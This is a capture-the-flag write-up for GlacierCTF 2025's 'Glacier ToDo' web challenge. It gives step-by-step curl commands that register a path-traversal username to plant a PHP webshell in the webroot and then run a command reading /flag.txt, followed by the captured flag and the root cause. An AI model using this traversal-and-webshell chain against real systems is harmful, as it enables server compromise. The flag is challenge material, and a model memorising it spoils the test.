# Write-up_GlacierCTF 2025 Web Glacier ToDo

Overview
- The app stores each user’s todos in `/tmp/todos/<username>` with no path sanitization.
- By registering a username like `../../var/www/html/shell.php` we write a todo file into the webroot.
- Todo titles and descriptions are saved verbatim, so adding `<?php … ?>` yields executable PHP when the crafted file is requested.

Exploit Steps (against the provided host)
1) Register a traversal username:
```
curl -c cookies -b cookies -F 'username=../../var/www/html/shell.php' -F 'password=p' \
  "https://f594725a5cdbb0e250199ed9bbf59b67.glacier-todo.web.glacierctf.com/api.php?path=/account/register"
```
2) Log in:
```
curl -c cookies -b cookies -F 'username=../../var/www/html/shell.php' -F 'password=p' \
  "https://f594725a5cdbb0e250199ed9bbf59b67.glacier-todo.web.glacierctf.com/api.php?path=/account/login"
```
3) Add a todo whose title runs PHP to read the flag:
```
curl -c cookies -b cookies --form-string "name=<?php system('cat /flag.txt'); ?>" --form-string "desc=x" \
  "https://f594725a5cdbb0e250199ed9bbf59b67.glacier-todo.web.glacierctf.com/api.php?path=/todos/add"
```
4) Fetch the webshell:
```
curl "https://f594725a5cdbb0e250199ed9bbf59b67.glacier-todo.web.glacierctf.com/shell.php"
```
This returns the flag:
```
gctf{OoPsY_D3!sYY_S3eMs_!_F0rGoT_S4n!tIzNg_My_sTuFF_Pr0p3rlY_0yLSO29XHJqc6E}
```

Root Cause
- Username is used directly as a filename in `web/api.php` without validation, enabling path traversal.
- Todo content is written as-is to that file, so when placed in the webroot it executes as PHP.
